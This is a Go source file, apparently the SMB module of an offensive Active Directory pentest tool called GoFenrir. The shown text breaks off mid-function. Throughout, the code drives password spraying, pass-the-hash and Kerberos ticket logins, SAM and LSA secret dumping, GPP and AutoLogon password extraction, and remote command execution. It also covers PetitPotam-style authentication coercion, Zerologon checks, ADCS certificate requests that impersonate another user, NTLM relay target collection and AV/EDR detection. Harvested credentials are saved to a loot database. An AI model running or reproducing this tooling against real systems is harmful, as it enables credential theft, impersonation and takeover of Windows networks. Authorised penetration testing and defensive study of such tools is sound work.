package root

import (
	"fmt"
	"net"
	"os"
	"strconv"
	"sync"
	"time"

	"strings"

	"github.com/0xbbuddha/GoFenrir/core"
	"github.com/0xbbuddha/GoFenrir/core/db"
	smbadcs "github.com/0xbbuddha/GoFenrir/modules/smb/adcs"
	smbcoerce "github.com/0xbbuddha/GoFenrir/modules/smb/coerce"
	smbcreds "github.com/0xbbuddha/GoFenrir/modules/smb/credentials"
	smbenum "github.com/0xbbuddha/GoFenrir/modules/smb/enumeration"
	smbexec "github.com/0xbbuddha/GoFenrir/modules/smb/exec"
	smbsecrets "github.com/0xbbuddha/GoFenrir/modules/smb/secrets"
	smbspider "github.com/0xbbuddha/GoFenrir/modules/smb/spider"
	"github.com/0xbbuddha/GoFenrir/protocols/smb"
	"github.com/spf13/cobra"
)

var (
	smbTarget            string
	smbUsername          string
	smbPassword          string
	smbHash              string
	smbLocalAuth         bool
	smbFromDB            bool
	smbTargetsFromDB     bool
	smbSAM               bool
	smbLSA               bool
	smbSecrets           bool
	smbKerberos          bool
	smbAESKey            string
	smbCCache            string
	smbKirbi             string
	smbKeytab            string
	smbDomain            string
	smbPort              int
	smbTimeout           int
	smbCheckShares       bool
	smbNullSession       bool
	smbGPPPasswords      bool
	smbRIDBrute          bool
	smbRIDStart          uint32
	smbRIDEnd            uint32
	smbLocalGroups       bool
	smbSessions          bool
	smbLoggedOn          bool
	smbWhoHasPriv        string
	smbServerInfo        bool
	smbEnumServices      bool
	smbEnumAV            bool
	smbServicesFilter    string
	smbCheckAutoLogon    bool
	smbEnumRPC           bool
	smbCoerceTo          string
	smbCoerceMethod      string
	smbZerologon         bool
	smbLSASettings       bool
	smbExec              string
	smbGetFile           string
	smbRelayList         string
	smbPutFile           string
	smbExecMethod        string
	smbNoOutput          bool
	smbSpider            string
	smbSpiderFilter      string
	smbSpiderDepth       int
	smbPasswordSpray     bool
	smbNoBruteforce      bool
	smbContinueOnSuccess bool
	smbLockoutThreshold  int
	smbNoBanner          bool
	smbOneline           bool
	smbListModules       bool
	smbModules           []string
	smbTimeroastRIDs     string
	smbTimeroastOut      string
	smbTimeroastOld      bool
	smbReqCert           bool
	smbCA                string
	smbCertTemplate      string
	smbAltUPN            string
)

// flag renders a security fact: the insecure state in red, the safe state in green.
func flag(insecure bool, insecureLabel, secureLabel string) string {
	if insecure {
		return fmt.Sprintf("%s%s%s", core.ColorRed, insecureLabel, core.ColorReset)
	}
	return fmt.Sprintf("%s%s%s", core.ColorGreen, secureLabel, core.ColorReset)
}

// smbBannerLine folds the host facts into a single compact line (used with
// --oneline), separated by a dim pipe for readability.
func smbBannerLine(hi smbenum.HostInfo) string {
	parts := make([]string, 0, 6)
	if hi.Name != "" {
		parts = append(parts, fmt.Sprintf("%s%s%s", core.ColorBlue, hi.Name, core.ColorReset))
	}
	if hi.OS != "" {
		parts = append(parts, hi.OS)
	}
	if hi.Dialect != "" {
		parts = append(parts, hi.Dialect)
	}
	parts = append(parts,
		"SMBv1:"+flag(hi.SMBv1Enabled, "enabled", "disabled"),
		"signing:"+flag(!hi.SigningRequired, "off", "on"),
		"null:"+flag(hi.NullSession, "allowed", "denied"),
	)
	sep := fmt.Sprintf("%s │ %s", core.ColorGray, core.ColorReset)
	return strings.Join(parts, sep)
}

// shortHostName returns the upper-cased NetBIOS-style label from a hostname or
// FQDN (winterfell.north.sevenkingdoms.local -> WINTERFELL) for the status column.
func shortHostName(h string) string {
	if i := strings.IndexByte(h, '.'); i > 0 {
		h = h[:i]
	}
	return strings.ToUpper(h)
}

// smbPortOpen does a single quick TCP connect so a host with nothing on the SMB
// port is skipped at once, instead of stacking a negotiate timeout per dialect.
func smbPortOpen(host string, port int) bool {
	timeout := smb.DialTimeout
	if timeout <= 0 {
		timeout = 5 * time.Second
	}
	conn, err := net.DialTimeout("tcp", net.JoinHostPort(host, strconv.Itoa(port)), timeout)
	if err != nil {
		return false
	}
	conn.Close()
	return true
}

var smbCmd = &cobra.Command{
	Use:   "smb [target...]",
	Short: "Interact with SMB (v1/v2/v3)",
	Run:   runSMB,
}

// newSMBSession opens the primary SMB session, using Kerberos (SPNEGO) when
// requested, otherwise NTLM / pass-the-hash.
func newSMBSession(host string, cred core.Credential) (*smb.Session, error) {
	if smbKerberos {
		return smb.NewKerberosSession(host, smbPort, smbDomain, cred.Username, cred.Password, cred.Hash,
			smb.KerberosAuth{AESKey: smbAESKey, CCache: smbCCache, Kirbi: smbKirbi, Keytab: smbKeytab})
	}
	return smb.NewSession(host, smbPort, smbDomain, cred.Username, cred.Password, cred.Hash)
}

func runSMB(cmd *cobra.Command, args []string) {
	if smbListModules {
		listSMBModules()
		return
	}
	if len(smbModules) > 0 {
		mods, err := selectSMBModules(smbModules)
		if err != nil {
			core.Failure(err.Error())
			os.Exit(1)
		}
		targets, err := resolveTargets(smbTarget, args, smbTargetsFromDB)
		if err != nil {
			core.Failure(err.Error())
			os.Exit(1)
		}
		// A single credential is enough for modules (no spray); an anonymous
		// session is fine for modules like timeroast that ignore it.
		var cred core.Credential
		if cs, _ := core.ParseCredentials(smbUsername, smbPassword, smbHash, false); len(cs) > 0 {
			cred = cs[0]
		}
		for _, host := range targets {
			out := &core.OutputBuffer{}
			out.Raw(core.StatusLine("SMB", host, smbPort, "", fmt.Sprintf("%s[*]%s module(s): %s", core.ColorBlue, core.ColorReset, strings.Join(smbModules, ", "))))
			session, _ := newSMBSession(host, cred) // nil on failure; modules report as needed
			for _, m := range mods {
				m.run(out, session, host)
			}
			if session != nil {
				session.Close()
			}
			out.Flush()
		}
		return
	}

	// --secrets is a convenience for SAM + LSA together.
	if smbSecrets {
		smbSAM, smbLSA = true, true
	}

	// With an action flag (enum/attack), compact the host banner to one line so
	// the results stay readable; a bare connection keeps the detailed tree.
	if hasActionFlag(cmd) {
		smbOneline = true
	}

	// Bound every dial so dead hosts in a range fail fast instead of hanging.
	smb.DialTimeout = time.Duration(smbTimeout) * time.Second

	targets, err := resolveTargets(smbTarget, args, smbTargetsFromDB)
	if err != nil {
		core.Failure(err.Error())
		os.Exit(1)
	}

	defer db.Close()
	initLoot()

	// Local auth: authenticate against the target's local SAM instead of the
	// domain. An empty NTLM domain makes the server fall back to its own
	// machine, which is what we want for local accounts.
	// shortcut: assumes empty domain == local SAM; if a target needs its
	// NetBIOS name instead, discover it via GetHostInfo and set it here.
	if smbLocalAuth {
		smbDomain = ""
	}

	// Any Kerberos material implies -k; with -k but no explicit ticket/key,
	// fall back to the ccache named by KRB5CCNAME.
	if smbAESKey != "" || smbCCache != "" || smbKirbi != "" || smbKeytab != "" {
		smbKerberos = true
	}
	if smbKerberos && smbCCache == "" && smbKirbi == "" && smbKeytab == "" && smbAESKey == "" {
		smbCCache = os.Getenv("KRB5CCNAME")
	}

	if smbNullSession {
		jobs := make([]core.Job, len(targets))
		for i, t := range targets {
			jobs[i] = core.Job{Target: t}
		}
		core.RunConcurrent(jobs, Threads, func(job core.Job) {
			out := &core.OutputBuffer{}
			out.Section(fmt.Sprintf("Null Session - %s", job.Target), 1)
			nullOk := smbenum.CheckNullSession(job.Target, smbPort)
			ipcOk := smbenum.CheckAnonymousIPCAccess(job.Target, smbPort)
			if nullOk {
				out.TreeEntryColored("Null session allowed", core.ColorRed, false)
			} else {
				out.TreeEntryColored("Null session denied", core.ColorGreen, false)
			}
			if ipcOk {
				out.TreeEntryColored("Anonymous IPC$ access allowed", core.ColorRed, true)
			} else {
				out.TreeEntryColored("Anonymous IPC$ access denied", core.ColorGreen, true)
			}
			out.Flush()
		})
		return
	}

	// --from-db: reuse a stored secret for -u when no -p/-H is given.
	if smbFromDB && smbUsername != "" && smbPassword == "" && smbHash == "" {
		if secret, isHash, ok := db.LookupSecret(smbDomain, smbUsername); ok {
			kind := "password"
			if isHash {
				smbHash, kind = secret, "hash"
			} else {
				smbPassword = secret
			}
			core.Info(fmt.Sprintf("[SMB] reusing stored %s for %s", kind, smbUsername))
		} else {
			core.Failure(fmt.Sprintf("[SMB] --from-db: no stored credential for %s", smbUsername))
			os.Exit(1)
		}
	}

	creds, err := core.ParseCredentials(smbUsername, smbPassword, smbHash, smbNoBruteforce)
	if err != nil {
		core.Failure(err.Error())
		os.Exit(1)
	}

	jobs := make([]core.Job, 0, len(targets)*len(creds))
	for _, target := range targets {
		for _, cred := range creds {
			jobs = append(jobs, core.Job{Target: target, Cred: cred})
		}
	}

	// When sweeping more than one host, dead IPs are skipped silently; for a
	// single explicit target we still report that nothing is listening.
	quiet := len(targets) > 1

	if smbPasswordSpray {
		var found *core.SuccessSet
		if !smbContinueOnSuccess {
			found = core.NewSuccessSet()
		}
		var lockout *core.AttemptCounter
		maxAttempts := 0
		if smbLockoutThreshold > 0 {
			lockout = core.NewAttemptCounter()
			maxAttempts = smbLockoutThreshold - 1 // keep one attempt in reserve
		}
		stats := &core.SprayStats{}
		core.RunConcurrent(jobs, Threads, func(job core.Job) {
			out := &core.OutputBuffer{}
			if found != nil && found.Found(job.Target, job.Cred.Username) {
				return
			}
			if lockout != nil {
				allowed, firstReject := lockout.Allow(job.Target, job.Cred.Username, maxAttempts)
				if !allowed {
					if firstReject {
						out.TreeEntryColored(fmt.Sprintf("%-30s skipped: lockout guard (threshold %d)", job.Cred.Username, smbLockoutThreshold), core.ColorYellow, false)
						out.Flush()
					}
					return
				}
			}
			if !smbPortOpen(job.Target, smbPort) {
				if !quiet {
					out.Failure(fmt.Sprintf("[SMB] %s - port %d closed/filtered", job.Target, smbPort))
					out.Flush()
				}
				return
			}
			_, err := smb.NewSession(job.Target, smbPort, smbDomain, job.Cred.Username, job.Cred.Password, job.Cred.Hash)
			handleSprayResult(out, stats, found, "smb", job, smbDomain, err)
			out.Flush()
		})
		if !JSONL {
			core.Info(stats.Line())
		}
		return
	}

	var relayMu sync.Mutex
	var relayHosts []string

	core.RunConcurrent(jobs, Threads, func(job core.Job) {
		out := &core.OutputBuffer{}

		if !smbPortOpen(job.Target, smbPort) {
			if !quiet {
				out.Failure(fmt.Sprintf("[SMB] %s - port %d closed/filtered", job.Target, smbPort))
				out.Flush()
			}
			return
		}

		host := job.Target
		// learn the hostname (for the column) and, when -d is omitted,
		// the domain, from an anonymous negotiate. Display only, so no data race
		// on the shared smbDomain and the bind is unaffected.
		fqdn, dnsDom := smb.DiscoverServerIdentity(host, smbPort)
		displayDomain := smbDomain
		if displayDomain == "" && !smbLocalAuth && !smbKerberos && dnsDom != "" {
			displayDomain = dnsDom
		}
		secret := job.Cred.Password
		if job.Cred.Hash != "" {
			secret = job.Cred.Hash
		}
		label := shortHostName(fqdn) // short NetBIOS name for the column (not the FQDN)

		session, err := newSMBSession(host, job.Cred)
		if err != nil {
			_, reason := core.ClassifyAuthError(err)
			out.Raw(core.StatusLine("SMB", host, smbPort, label,
				fmt.Sprintf("%s[-]%s %s\\%s:%s %s", core.ColorRed, core.ColorReset, displayDomain, job.Cred.Username, secret, reason)))
			out.Flush()
			return
		}

		var hi smbenum.HostInfo
		if !smbNoBanner || smbRelayList != "" {
			hi = smbenum.GetHostInfo(session, host, smbPort)
			if hi.Name != "" {
				label = strings.ToUpper(hi.Name)
			}
		}
		// Collect NTLM-relay candidates: hosts that do not require SMB signing.
		if smbRelayList != "" && !hi.SigningRequired {
			relayMu.Lock()
			relayHosts = append(relayHosts, host)
			relayMu.Unlock()
		}
		// Local admin heuristic: only admins can reach ADMIN$.
		admin := session.Client.TreeConnect("ADMIN$") == nil

		authBody := fmt.Sprintf("%s[+]%s %s\\%s:%s", core.ColorGreen, core.ColorReset, displayDomain, job.Cred.Username, secret)
		if admin {
			authBody += fmt.Sprintf(" %s(admin)%s", core.ColorRed, core.ColorReset)
		}
		if smbOneline && !smbNoBanner {
			authBody += "  " + smbBannerLine(hi)
		}
		out.Raw(core.StatusLine("SMB", host, smbPort, label, authBody))

		sign := ""
		if !smbNoBanner {
			sign = "required"
			if !hi.SigningRequired {
				sign = "not required"
			}
		}
		db.AddHost(db.Host{IP: host, Name: label, Domain: displayDomain, OS: hi.OS, Signing: sign})
		db.AddCred(db.Cred{Domain: displayDomain, Username: job.Cred.Username, Secret: secret, IsHash: job.Cred.Hash != ""})
		if admin {
			db.AddAdmin(db.Admin{IP: host, Domain: displayDomain, Username: job.Cred.Username})
		}

		if !smbNoBanner && !smbOneline {
			out.Section(fmt.Sprintf("Host - %s", job.Target), 1)
			if hi.Name != "" {
				out.TreeDetail("Name", hi.Name, false)
			}
			if hi.OS != "" {
				out.TreeDetail("OS", hi.OS, false)
			}
			out.TreeDetail("Dialect", hi.Dialect, false)
			out.TreeDetail("SMBv1", flag(hi.SMBv1Enabled, "enabled", "disabled"), false)
			out.TreeDetail("Signing", flag(!hi.SigningRequired, "not required", "required"), false)
			out.TreeDetail("Null session", flag(hi.NullSession, "allowed", "denied"), true)
		}

		if smbServerInfo {
			info, err := smbenum.GetServerInfo(session)
			if err != nil {
				out.Failure(fmt.Sprintf("[SMB] Server Info: %s", core.FriendlyError(err)))
			} else {
				out.Section("Server Info", 1)
				label := info.Version
				if info.OSHint != "" {
					label = fmt.Sprintf("%s (%s)", info.Version, info.OSHint)
				}
				hasComment := info.Comment != ""
				out.TreeDetail("Name", info.Name, false)
				out.TreeDetail("OS", label, false)
				out.TreeDetail("Roles", smbenum.FormatServerType(info.Roles), !hasComment)
				if hasComment {
					out.TreeDetail("Comment", info.Comment, true)
				}
			}
		}

		if smbGPPPasswords && smbKerberos && job.Cred.Password == "" && job.Cred.Hash == "" {
			// GPP search uses a separate NTLM SMB client, not the Kerberos
			// session, so a ccache/ticket alone cannot drive it.
			out.Failure("[SMB] GPP Passwords: not supported with Kerberos (ccache); provide -p or -H")
		} else if smbGPPPasswords {
			entries, err := smbcreds.FindGPPPasswords(job.Target, smbPort, smbDomain, job.Cred.Username, job.Cred.Password, job.Cred.Hash)
			if err != nil {
				out.Failure(fmt.Sprintf("[SMB] GPP Passwords: %s", core.FriendlyError(err)))
			} else if len(entries) == 0 {
				out.Section("GPP Passwords", 0)
				out.TreeEntry("No cpassword found in SYSVOL", true)
			} else {
				out.Section("GPP Passwords", len(entries))
				for i, e := range entries {
					last := i == len(entries)-1
					label := e.UserName
					if label == "" {
						label = e.RunAs
					}
					if label == "" {
						label = "(unknown)"
					}
					out.TreeEntryColored(label, core.ColorRed, last)
					if e.NewName != "" {
						out.TreeDetail("NewName", e.NewName, false)
					}
					out.TreeDetail("CPassword", e.CPassword, false)
					out.TreeDetail("Password", e.Password, false)
					out.TreeDetail("File", e.FilePath, true)
					if e.Password != "" && label != "(unknown)" {
						db.AddCred(db.Cred{Domain: displayDomain, Username: label, Secret: e.Password, IsHash: false})
					}
				}
			}
		}

		if smbRIDBrute {
			domains, err := smbenum.RIDBrute(session, smbRIDStart, smbRIDEnd)
			if err != nil {
				out.Failure(fmt.Sprintf("[SMB] RID Brute: %s", core.FriendlyError(err)))
			} else {
				for _, dom := range domains {
					total := len(dom.Users) + len(dom.Groups) + len(dom.Aliases)
					out.Section(fmt.Sprintf("Domain: %s", dom.Name), total)
					all := make([]smbenum.SAMREntry, 0, total)
					all = append(all, dom.Users...)
					all = append(all, dom.Groups...)
					all = append(all, dom.Aliases...)
					for i, e := range all {
						last := i == len(all)-1
						label := fmt.Sprintf("[RID %-5d] %s (%s)", e.RID, e.Name, e.Type)
						var color string
						switch e.Type {
						case "user":
							color = core.ColorGreen
						case "computer":
							color = core.ColorYellow
						default:
							color = core.ColorBlue
						}
						out.TreeEntryColored(label, color, last)
					}
				}
			}
		}

		if smbLoggedOn {
			users, err := smbenum.LoggedOnUsers(session)
			if err != nil {
				out.Failure(fmt.Sprintf("[SMB] LoggedOn: %s", core.FriendlyError(err)))
			} else {
				out.Section("Logged-on Users", len(users))
				for i, u := range users {
					last := i == len(users)-1
					label := u.Username
					if u.LogonDomain != "" {
						label = u.LogonDomain + "\\" + u.Username
					}
					out.TreeEntryColored(label, core.ColorYellow, last)
				}
			}
		}

		if smbSessions {
			sessions, err := smbenum.EnumSessions(session)
			if err != nil {
				out.Failure(fmt.Sprintf("[SMB] Sessions: %s", core.FriendlyError(err)))
			} else {
				out.Section("Active Sessions", len(sessions))
				for i, s := range sessions {
					last := i == len(sessions)-1
					label := fmt.Sprintf("%s -> %s", s.Client, s.Username)
					if s.Time > 0 {
						label += fmt.Sprintf(" (connected %s, idle %s)", fmtDuration(s.Time), fmtDuration(s.IdleTime))
					}
					out.TreeEntryColored(label, core.ColorYellow, last)
				}
			}
		}

		if smbWhoHasPriv != "" {
			privs, err := smbenum.WhoHasPriv(session, smbWhoHasPriv)
			if err != nil {
				out.Failure(fmt.Sprintf("[SMB] Who-Has-Priv: %s", core.FriendlyError(err)))
			} else if len(privs) == 0 {
				out.Section("Privileges", 0)
				out.TreeEntry("No accounts found holding the specified privilege(s)", true)
			} else {
				out.Section("Privileges", len(privs))
				for pi, pe := range privs {
					lastPriv := pi == len(privs)-1
					out.TreeEntryColored(pe.Privilege, core.ColorYellow, lastPriv && len(pe.Holders) == 0)
					for hi, h := range pe.Holders {
						lastHolder := hi == len(pe.Holders)-1
						label := h.Name
						if h.Name != h.SID {
							label = fmt.Sprintf("%s (%s)", h.Name, h.SID)
						}
						out.TreeDetail("holder", label, lastPriv && lastHolder)
					}
				}
			}
		}

		if smbLSASettings {
			lsa, err := smbenum.GetLSASettings(session)
			if err != nil {
				out.Failure(fmt.Sprintf("[SMB] LSA Settings: %s", core.FriendlyError(err)))
			} else {
				out.Section("LSA Settings", 1)
				// WDigest clear-text password storage
				if lsa.WDigestEnabled != nil {
					if *lsa.WDigestEnabled == 1 {
						out.TreeEntryColored("WDigest: ENABLED (clear-text passwords in LSASS)", core.ColorRed, false)
					} else {
						out.TreeEntryColored("WDigest: disabled", core.ColorGreen, false)
					}
				} else {
					out.TreeEntryColored("WDigest: not configured (default disabled)", core.ColorGreen, false)
				}
				// LSA PPL protection
				if lsa.RunAsPPL != nil {
					if *lsa.RunAsPPL >= 1 {
						out.TreeEntryColored(fmt.Sprintf("RunAsPPL: %d (LSA protected process)", *lsa.RunAsPPL), core.ColorGreen, false)
					} else {
						out.TreeEntryColored("RunAsPPL: 0 (LSA not protected)", core.ColorRed, false)
					}
				}
				// LM compatibility
				if lsa.LmCompatLevel != nil {
					out.TreeDetail("LmCompatibilityLevel", smbenum.LmCompatLevelString(*lsa.LmCompatLevel), false)
				}
				// Null session restrictions
				if lsa.RestrictAnonymous != nil {
					out.TreeDetail("RestrictAnonymous", fmt.Sprintf("%d", *lsa.RestrictAnonymous), false)
				}
				if lsa.RestrictAnonymousSAM != nil {
					out.TreeDetail("RestrictAnonymousSAM", fmt.Sprintf("%d", *lsa.RestrictAnonymousSAM), false)
				}
				if lsa.NoLMHash != nil {
					out.TreeDetail("NoLMHash", fmt.Sprintf("%d", *lsa.NoLMHash), true)
				}
			}
		}

		if smbCheckAutoLogon {
			al, err := smbenum.GetAutoLogon(session)
			if err != nil {
				out.Failure(fmt.Sprintf("[SMB] AutoLogon: %s", core.FriendlyError(err)))
			} else {
				out.Section("AutoLogon", 1)
				if al.Enabled {
					out.TreeEntryColored("AutoAdminLogon: ENABLED", core.ColorRed, false)
				} else {
					out.TreeEntryColored("AutoAdminLogon: disabled", core.ColorGreen, false)
				}
				hasUser := al.Username != ""
				hasPass := al.Password != ""
				hasDomain := al.Domain != ""
				last := !hasUser && !hasPass && !hasDomain
				if last {
					out.TreeEntry("No credentials stored", true)
				} else {
					if hasDomain {
						out.TreeDetail("Domain", al.Domain, false)
					}
					if hasUser {
						out.TreeDetail("Username", al.Username, !hasPass)
					}
					if hasPass {
						out.TreeDetail("Password", al.Password, true)
					}
				}
			}
		}

		if smbEnumRPC {
			endpoints, err := smbenum.EnumRPCEndpoints(session)
			if err != nil {
				out.Failure(fmt.Sprintf("[SMB] RPC Endpoints: %s", core.FriendlyError(err)))
			} else {
				out.Section("RPC Endpoints", len(endpoints))
				for i, ep := range endpoints {
					last := i == len(endpoints)-1
					id := ep.UUID
					if ep.Name != "" {
						id = ep.Name
					}
					label := fmt.Sprintf("[v%-5s] %s via %s[%s]", ep.Version, id, ep.Transport, ep.Endpoint)
					if ep.Protocol != "" {
						label += fmt.Sprintf(" (%s)", ep.Protocol)
					} else if ep.Annotation != "" && ep.Annotation != ep.Name {
						label += fmt.Sprintf(" (%s)", ep.Annotation)
					}
					var color string
					if ep.Name != "" {
						color = core.ColorGreen
					} else {
						color = core.ColorYellow
					}
					out.TreeEntryColored(label, color, last)
				}
			}
		}

		if smbZerologon {
			res, err := smbenum.CheckZerologon(session)
			if err != nil {
				out.Failure(fmt.Sprintf("[SMB] Zerologon: %s", core.FriendlyError(err)))
			} else {
				out.Section("Zerologon (CVE-2020-1472)", 1)
				if res.Vulnerable {
					out.TreeEntryColored(fmt.Sprintf("VULNERABLE - %s accepted a zero credential (%d attempts)", res.DCName, res.Attempts), core.ColorRed, true)
				} else {
					out.TreeEntryColored(fmt.Sprintf("not vulnerable (%s, %d attempts)", res.DCName, res.Attempts), core.ColorGreen, true)
				}
			}
		}

		if smbCoerceTo != "" {
			label, coerce := "PetitPotam", smbcoerce.PetitPotam
			switch strings.ToLower(smbCoerceMethod) {
			case "printerbug":
				label, coerce = "PrinterBug", smbcoerce.PrinterBug
			case "shadowcoerce":
				label, coerce = "ShadowCoerce", smbcoerce.ShadowCoerce
			case "dfscoerce":
				label, coerce = "DFSCoerce", smbcoerce.DFSCoerce
			}
			result, err := coerce(session, smbCoerceTo)
			if err != nil {
				out.Failure(fmt.Sprintf("[SMB] Coerce (%s): %s", label, core.FriendlyError(err)))
			} else {
				out.Section(fmt.Sprintf("Coerce (%s)", label), 1)
				if result.Triggered {
					pipeLabel := ""
					if result.Pipe != "" {
						pipeLabel = fmt.Sprintf(" via %s", result.Pipe)
					}
					out.TreeEntryColored(fmt.Sprintf("Coercion sent%s -> %s (%s)", pipeLabel, smbCoerceTo, result.Status), core.ColorRed, true)
				} else {
					out.TreeEntryColored(result.Status, core.ColorGreen, true)
				}
			}
		}

		if smbReqCert {
			cn := job.Cred.Username
			base := cn
			if smbAltUPN != "" {
				if i := strings.IndexByte(smbAltUPN, '@'); i > 0 {
					base = smbAltUPN[:i]
				} else {
					base = smbAltUPN
				}
			}
			res, err := smbadcs.RequestCert(session, smbCA, smbCertTemplate, cn, smbAltUPN)
			if err != nil {
				out.Failure(fmt.Sprintf("[SMB] Request Cert: %s", core.FriendlyError(err)))
			} else {
				certPath, keyPath := base+".crt", base+".key"
				out.Section("Certificate request", 1)
				out.TreeDetail("CA", smbCA, false)
				out.TreeDetail("Template", smbCertTemplate, false)
				if smbAltUPN != "" {
					out.TreeDetail("Impersonated (SAN)", smbAltUPN, false)
				}
				out.TreeDetail("Request ID", fmt.Sprintf("%d", res.RequestID), false)
				if err := res.WritePEM(certPath, keyPath); err != nil {
					out.Failure(fmt.Sprintf("[SMB] Request Cert: write: %s", core.FriendlyError(err)))
				} else {
					out.TreeDetail("cert", certPath, false)
					out.TreeDetail("key", keyPath, false)
					out.TreeDetail("auth with", fmt.Sprintf("gf ldap <dc> -u %s --cert %s --key %s", base, certPath, keyPath), true)
				}
			}
		}

		if smbEnumAV {
			avs, err := smbenum.DetectAV(session)
			if err != nil {
				out.Failure(fmt.Sprintf("[SMB] AV/EDR: %s", core.FriendlyError(err)))
			} else {
				out.Section("AV/EDR", len(avs))
				for i, h := range avs {
					out.TreeEntryColored(fmt.Sprintf("%s (%s)", h.Product, h.Status()), core.ColorRed, i == len(avs)-1)
				}
			}
		}

		if smbEnumServices {
			svcs, err := smbenum.EnumServices(session, smbServicesFilter)
			if err != nil {
				out.Failure(fmt.Sprintf("[SMB] Services: %s", core.FriendlyError(err)))
			} else {
				out.Section("Services", len(svcs))
				for i, svc := range svcs {
					lastSvc := i == len(svcs)-1

					type kv struct{ k, v string }
					var details []kv
					if svc.DisplayName != "" && svc.DisplayName != svc.Name {
						details = append(details, kv{"Display", svc.DisplayName})
					}
					if svc.BinaryPath != "" {
						details = append(details, kv{"Path", svc.BinaryPath})
					}
					if svc.Account != "" {
						details = append(details, kv{"Account", svc.Account})
					}
					if svc.StartType != "" {
						details = append(details, kv{"Start", svc.StartType})
					}

					var color string
					switch svc.State {
					case "Running":
						color = core.ColorGreen
					case "Stopped":
						color = core.ColorRed
					default:
						color = core.ColorYellow
					}
					label := fmt.Sprintf("[%-12s] %s", svc.State, svc.Name)
					out.TreeEntryColored(label, color, lastSvc && len(details) == 0)
					for di, d := range details {
						out.TreeDetail(d.k, d.v, lastSvc && di == len(details)-1)
					}
				}
			}
		}

		if smbLocalGroups {
			groups, err := smbenum.LocalGroups(session)
			if err != nil {
				out.Failure(fmt.Sprintf("[SMB] Local Groups: %s", core.FriendlyError(err)))
			} else {
				for _, g := range groups {
					out.Section(fmt.Sprintf("Group: %s (RID %d)", g.Name, g.RID), len(g.Members))
					for i, m := range g.Members {
						last := i == len(g.Members)-1
						label := m.Name
						if m.Name == m.SID {
							label = m.SID
						} else {
							label = fmt.Sprintf("%s (%s)", m.Name, m.SID)
						}
						var color string
						switch m.Type {
						case "user":
							color = core.ColorGreen
						case "computer":
							color = core.ColorYellow
						default:
							color = core.ColorBlue
						}
						out.TreeEntryColored(label, color, last)
					}
				}
			}
		}

		if smbCheckShares {
			shares, fallback, err := smbenum.DiscoverShares(session)
			if err != nil {
				out.Failure(fmt.Sprintf("[SMB] Shares: %s", core.FriendlyError(err)))
			} else {
				title := "Shares"
				if fallback {
					title = "Shares (enumeration denied, probed common names)"
				}
				out.Section(title, len(shares))
				// Aligned table: SHARE  ACCESS  TYPE  REMARK (widths computed so
				// columns line up; only ACCESS is coloured).
				nameW, typeW := len("SHARE"), len("TYPE")
				for _, sh := range shares {
					if len(sh.Name) > nameW {
						nameW = len(sh.Name)
					}
					if len(sh.TypeLabel) > typeW {
						typeW = len(sh.TypeLabel)
					}
				}
				const accessW = len("READ,WRITE")
				out.Raw(fmt.Sprintf("  %s%-*s  %-*s  %-*s  %s%s",
					core.ColorGray, nameW, "SHARE", accessW, "ACCESS", typeW, "TYPE", "REMARK", core.ColorReset))
				for _, sh := range shares {
					access, color := "no access", core.ColorRed
					switch {
					case sh.CanRead && sh.CanWrite:
						access, color = "READ,WRITE", core.ColorYellow
					case sh.CanWrite:
						access, color = "WRITE", core.ColorYellow
					case sh.CanRead:
						access, color = "READ", core.ColorGreen
					}
					out.Raw(fmt.Sprintf("  %-*s  %s%-*s%s  %-*s  %s",
						nameW, sh.Name, color, accessW, access, core.ColorReset, typeW, sh.TypeLabel, sh.Comment))
					db.AddShare(db.Share{IP: job.Target, Name: sh.Name, Type: sh.TypeLabel, Access: access, Remark: sh.Comment})
				}
			}
		}

		if smbSAM {
			hashes, err := smbsecrets.DumpSAM(session)
			if err != nil {
				out.Failure(fmt.Sprintf("[SMB] SAM: %s", core.FriendlyError(err)))
			} else {
				out.Section("SAM Hashes", len(hashes))
				for i, h := range hashes {
					out.TreeEntryColored(fmt.Sprintf("%s:%d:aad3b435b51404eeaad3b435b51404ee:%s:::", h.Username, h.RID, h.NTHash),
						core.ColorReset, i == len(hashes)-1)
					db.AddCred(db.Cred{Domain: job.Target, Username: h.Username, Secret: h.NTHash, IsHash: true})
				}
			}
		}

		if smbLSA {
			secrets, err := smbsecrets.DumpLSA(session)
			if err != nil {
				out.Failure(fmt.Sprintf("[SMB] LSA: %s", core.FriendlyError(err)))
			} else {
				out.Section("LSA Secrets", len(secrets))
				for i, s := range secrets {
					out.TreeEntryColored(fmt.Sprintf("%s: %s", s.Name, s.Value), core.ColorReset, i == len(secrets)-1)
					if strings.HasPrefix(s.Name, "$MACHINE.ACC") {
						db.AddCred(db.Cred{Domain: job.Target, Username: s.Name, Secret: s.Value, IsHash: true})
					}
				}
			}
		}

		if smbExec != "" {
			var output string
			var err error
			switch strings.ToLower(smbExecMethod) {
			case "atexec":
				output, err = smbexec.AtExec(session, smbExec)
			default:
				output, err = smbexec.Exec(session, smbExec)
			}
			if err != nil {
				out.Failure(fmt.Sprintf("[SMB] Exec: %s", core.FriendlyError(err)))
			} else if !smbNoOutput {
				lines := strings.Split(strings.TrimRight(output, "\r\n"), "\n")
				out.Section(fmt.Sprintf("Exec: %s", smbExec), len(lines))
				for i, l := range lines {
					out.TreeEntryColored(strings.TrimRight(l, "\r"), core.ColorReset, i == len(lines)-1)
				}
			}
		}

		if smbSpider != "" {
			spiderOpts := smbspider.Options{
				Share:  smbSpider,
				Depth:  smbSpiderDepth,
				Filter: smbSpiderFilter,
			}
			files, err := smbspider.Spider(session, spiderOpts)
			if err != nil {
				out.Failure(fmt.Sprintf("[SMB] Spider: %s", core.FriendlyError(err)))
			} else {
				shareLabel := smbSpider
				if smbSpiderFilter != "" {
					shareLabel = fmt.Sprintf("%s (filter: %s)", smbSpider, smbSpiderFilter)
				}
				out.Section(fmt.Sprintf("Spider %s", shareLabel), len(files))
				for i, f := range files {
					last := i == len(files)-1
					label := fmt.Sprintf("[%s] %s", f.Share, f.Path)
					if f.Size > 0 {
						label += fmt.Sprintf(" (%s)", fmtSize(f.Size))
					}
					out.TreeEntryColored(label, core.ColorGreen, last)
				}
				if len(files) == 0 {
					out.TreeEntry("No matching files found", true)
				}
			}
		}

		if smbGetFile != "" {
			share, remote, local, ok := parse3(smbGetFile)
			if !ok {
				out.Failure("[SMB] Get File: expected SHARE:REMOTEPATH:LOCALPATH")
			} else if data, err := smbspider.ReadFile(session, share, remote); err != nil {
				out.Failure(fmt.Sprintf("[SMB] Get File: %s", core.FriendlyError(err)))
			} else if err := os.WriteFile(local, data, 0o600); err != nil {
				out.Failure(fmt.Sprintf("[SMB] Get File: %s", err.Error()))
			} else {
				out.Section("Get File", 1)
